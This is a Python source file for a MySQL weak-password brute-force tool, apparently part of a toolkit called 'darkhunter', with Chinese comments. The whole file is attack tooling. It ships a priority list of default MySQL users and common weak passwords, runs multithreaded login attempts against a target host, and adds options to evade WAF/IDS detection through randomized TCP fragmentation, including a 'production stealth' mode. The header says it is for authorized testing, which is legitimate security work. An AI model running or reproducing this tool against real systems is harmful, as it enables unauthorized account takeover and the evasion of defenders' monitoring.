#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : PycharmProject
@File : mysql_brute.py
@Author : 星澄河阮
@Time : 2026/6/25
@脚本说明 :
MySQL 弱口令爆破工具(模块化,TCP 全随机分片绕过 WAF/IDS)
依赖 mysql_utils 模块,仅限授权测试使用。

【主循环特性】
- try_mysql_login 返回 LoginResult dataclass(与 try_redis_login 对称)
- delay 节流下放到 worker 入口(per-worker jitter),主循环不再 sleep
- UNREACHABLE(网络错)不计入 error_count,只 ERROR(协议错)计入
- --max-errors CLI 默认 100(与 redis_brute 对齐)

【输出与日志】
- 结果落盘文件权限 0600(避免弱口令清单被同机其他用户读到)

【典型使用】
  python mysql_brute.py -H 192.168.88.66 -U users.txt -PASS passwd.txt -t 10 --delay 0.1
"""

import argparse
import logging
import os
import sys
from functools import partial
from pathlib import Path

from tools.mysql_utils import try_mysql_login
from tools.dict_loader import load_lines  # R4 通用加载器
from tools.login_result import LoginStatus
from tools.brute_runner import run_brute  # R1 通用主循环
from tools.net_utils import precheck_port  # L1:统一下沉
from tools.result_writer import mask_credential, save_result  # R5 + H1:密码遮蔽(对齐 web/redis_brute)
from tools.waf_detect import WafMode, probe_waf, prompt_user_waf_mode  # WAF Round: 探测 + opt-in 分片

# L3:日志配置走顶层入口(dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger
configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100  # 与 redis_brute 对齐


# === Round 1:字典优先级常量(高频用户 + Top 弱口令,提前到字典首位)===
# 实测依据:SecLists mysql-default + rockyou top 100 + 实战 MySQL 弱口令统计
# PRIORITY_USERS:8 个"MySQL 实战必测"用户,大概率有弱口令账户
# PRIORITY_PASSES:12 条覆盖 空 / 同名 / Top 数字 / Top 英文 / 厂商默认
# 字典之外的用户/密码放在 priority 之后,正常遍历
PRIORITY_USERS = (
    'root',         # MySQL 默认 root(永远排第 1)
    'admin',        # 通用管理员
    'mysql',        # MySQL 系统账户(5.x/8.x 默认存在)
    'test',         # 测试账户(默认无密码或 test/test)
    'replicator',   # 主从复制账户(实战常见弱口令)
    'backup',       # 备份账户
    'sa',           # SQL Server 习惯命名,部分 MySQL 也用
    'guest',        # 通用访客
)
PRIORITY_PASSES = (
    '',             # 空密码 — MySQL 5.x anonymous user 默认场景
    'root',         # 同用户名(最常见)
    'admin',
    'mysql',
    '123456',       # Top 1 弱口令
    'password',     # Top 2
    'test',         # test 用户默认
    '12345678',     # Top 3
    'qwerty',       # Top 4
    'abc123',       # Top 5
    '654321',       # 中文圈常用数字
    'toor',         # root 反写
)


# 本地 load_file 已删(R4) — 改用 dict_loader.load_lines(导入别名)
load_file = load_lines  # 向后兼容老调用方


def _resolve_waf_mode(args, host, port, timeout):
    """根据 --waf-mode 和探测结果, 决定是否启用 TCP 分片

    WAF Round (2026-06-28): 从"默认总是分片"反转为"opt-in"。

    优先级:
    1. --no-split-handshake (alias, 强制 off, 向后兼容 Round 3 之前的用户脚本)
    2. --waf-mode off (明确禁用分片)
    3. --waf-mode on  (明确启用分片)
    4. --waf-mode auto (默认, 探测后决定; 不明确时交互提示)

    :param args: argparse Namespace (需含 no_split_handshake, waf_mode)
    :param host: 目标 IP
    :param port: 目标端口
    :param timeout: 探测超时秒数
    :return: True=启用分片, False=禁用分片
    """
    # 1) alias 优先 (向后兼容 Round 3 之前的用户脚本)
    if args.no_split_handshake:
        logger.info("[] --no-split-handshake (alias) 强制禁用 TCP 分片")
        return False

    # 2) 用户明确指定
    if args.waf_mode == "off":
        logger.info("[] --waf-mode off 禁用 TCP 分片")
        return False
    if args.waf_mode == "on":
        logger.info("[] --waf-mode on 强制启用 TCP 分片")
        return True

    # 3) auto: 探测
    logger.info("[*] --waf-mode auto, 开始 WAF 探测...")
    try:
        result = probe_waf(host, port, protocol="mysql", timeout=timeout)
    except Exception as e:
        # 探测本身失败 → 默认 off (用户偏好保守)
        logger.warning(f"[!] WAF 探测失败: {type(e).__name__}: {e}, 默认禁用分片")
        return False

    if result.detected is True:
        logger.info(f"[+] WAF 探测命中: {result.reason}, 启用 TCP 分片")
        return True
    if result.detected is False:
        logger.info(f"[] WAF 探测未命中: {result.reason}, 禁用 TCP 分片")
        return False

    # 不明确, 交互提示
    logger.warning(f"[!] {result.reason}")
    user_mode = prompt_user_waf_mode(result)
    if user_mode == WafMode.ON:
        return True
    if user_mode == WafMode.OFF:
        return False
    return False  # auto 默认 off (用户已选过 prompt, 不重复问)


def scan_target(host, port, users, passwords, threads=10, timeout=3,
                delay=0, max_errors=MAX_ERRORS_DEFAULT,
                no_split_handshake=False, no_split=False,
                quiet=False):
    """多线程爆破,返回 [(user, password), ...](R1:走通用 run_brute)

    quiet (Round 6):True 时抑制终端打印的命中消息(日志仍记录,结果仍落盘)。
    适用于:大规模爆破 / 已设 --output / 不希望终端被 hit 信息刷屏。

    WAF Round: 加 no_split 参数 (WAF 探测 off 后透传),优先级:
    no_split > no_split_handshake (WAF 强制 off 覆盖所有阶段)。
    """
    if not precheck_port(host, port, timeout=timeout):
        logger.error(f"[-] {host}:{port} 端口不可达或未开放")
        return []
    if not precheck_port(host, port, timeout=timeout):
        logger.error(f"[-] {host}:{port} 端口不可达或未开放")
        return []

    # 优先级排序:PRIORITY_USERS 优先 → 字典其余用户;密码同
    ordered_users = list(PRIORITY_USERS) + [u for u in users if u not in PRIORITY_USERS]
    ordered_passes = list(PRIORITY_PASSES) + [p for p in passwords if p not in PRIORITY_PASSES]

    # task tuple: (host, port, user, pwd, timeout, delay) — 6 元
    tasks = [(host, port, user, pwd, timeout, delay)
             for user in ordered_users
             for pwd in ordered_passes]

    # M7 + WAF Round: no_split_handshake / no_split 通过 functools.partial 注入,
    # 避免改 task tuple 形状。WAF 强制 off 优先于 M7 alias
    bound_login = partial(try_mysql_login,
                          no_split_handshake=no_split_handshake,
                          no_split=no_split)
    label = f"{host}:{port} (TCP 全随机分片已启用)" if not no_split \
            else f"{host}:{port} (--waf-mode off 禁用分片)"
    ret = run_brute(
        try_login=bound_login,
        tasks=tasks,
        threads=threads, max_errors=max_errors,
        host_port_label=label,
        suppress_print=quiet,    # Round 6:quiet 抑制 SUCCESS 终端 print
    )
    # found 元素是 (host, port, user, pwd, timeout, delay),提取 (user, pwd)
    return [(t[2], t[3]) for t in ret["found"]]


def build_parser() -> argparse.ArgumentParser:
    """构建 argparse parser (供 darkhunter dispatcher 复用, --help 自动彩色渲染)."""
    parser = argparse.ArgumentParser(
        description="MySQL 弱口令爆破工具 (TCP 全随机分片,仅限授权测试)",
        epilog=(
            "示例 (按场景):\n"
            "  1) 内网/测试环境(高速):  -t 20 --no-split-handshake              (实测 88.66:3306: 475 req/s)\n"
            "  2) 内网默认(平衡):       -t 10                                    (实测 11 req/s,稳)\n"
            "  3) 生产隐蔽(WAF 前):     -t 30 --delay 0.1                        (实测 27 req/s,隐蔽)\n"
            "  4) 慢网/WAN:             --timeout 5                               (默认 3s 偏短)\n"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("-H", "--host", required=True, help="目标主机")
    parser.add_argument("-P", "--port", type=int, default=3306, help="目标端口 (默认3306)")
    parser.add_argument("-U", "--users", default="sys_name.txt", help="用户名字典文件")
    parser.add_argument("-PASS", "--passwords", default="passwd.txt", help="密码字典文件")
    parser.add_argument("-t", "--threads", type=int, default=10,
                        help="并发线程数 (默认10;内网推荐 20-30,WAN/生产推荐 5-10)")
    parser.add_argument("--timeout", type=int, default=3,
                        help="连接超时秒数 (默认3;LAN 1-3s 足够,WAN/慢网 5s+)")
    parser.add_argument("--delay", type=float, default=0,
                        help="每次尝试间隔秒数 (默认0;推荐 0.1 防 WAF 封 IP)")
    parser.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                        help="连续协议错误上限(默认 100,与 redis_brute 对齐)")
    parser.add_argument("--no-split-handshake", action="store_true",
                        help="handshake 阶段(auth response)不分片,加速 ~30x(R3 实测 88.66:3306: False=11 req/s → True=378 req/s)。"
                             "适用:目标无 WAF/IDS / 内网 / 自己搭的测试服务;有 WAF 时保持默认 False。"
                             "WAF Round: 保留作 --waf-mode off 的 alias")
    parser.add_argument("--waf-mode", choices=["auto", "on", "off"], default="auto",
                        help="WAF 探测模式 (WAF Round 2026-06-28): "
                             "auto=探测后决定 (默认), "
                             "on=强制启用分片, "
                             "off=禁用分片。默认行为从'总是分片'反转为'opt-in'。")
    parser.add_argument("--output", help="保存发现的弱口令到文件(权限 0600)")
    parser.add_argument("--quiet", action="store_true",
                        help="抑制终端打印的命中消息(日志仍记录,结果仍落盘 --output)")
    parser.add_argument("--no-color", action="store_true",
                        help="关闭 ANSI 颜色 (也可通过 NO_COLOR=1 环境变量)")

    return parser


def main():
    parser = build_parser()
    args = parser.parse_args()

    # 统一颜色开关: --no-color 或 NO_COLOR 环境变量 → 关闭
    if args.no_color or os.environ.get("NO_COLOR") is not None:
        from setting.color import set_enabled
        set_enabled(False)

    # 文件存在性检查
    if not Path(args.users).is_file():
        logger.error(f"用户字典文件不存在: {args.users}")
        sys.exit(1)
    if not Path(args.passwords).is_file():
        logger.error(f"密码字典文件不存在: {args.passwords}")
        sys.exit(1)

    users = load_file(args.users)
    if not users:
        logger.error("用户字典为空或不存在")
        sys.exit(1)

    passwords = load_file(args.passwords)
    if not passwords:
        logger.error("密码字典为空或不存在")
        sys.exit(1)

    # WAF Round: 探测后决定是否分片 → 透传给 scan_target
    use_split = _resolve_waf_mode(args, args.host, args.port, args.timeout)
    creds = scan_target(
        args.host, args.port, users, passwords,
        threads=args.threads, timeout=args.timeout,
        delay=args.delay, max_errors=args.max_errors,
        no_split_handshake=args.no_split_handshake,  # M7 alias
        no_split=not use_split,                       # WAF Round
        quiet=args.quiet,    # Round 6:抑制终端打印的命中消息
    )

    if creds and args.output:
        for u, p in creds:
            # H1:密码 mask_credential 遮蔽(对齐 web/redis_brute, 符合本项目 §2.4)
            save_result(args.output, f"{args.host}:{args.port} 用户名:{u} 密码:{mask_credential(p)}")
        logger.info(f"结果已保存至 {args.output}")


if __name__ == "__main__":
    main()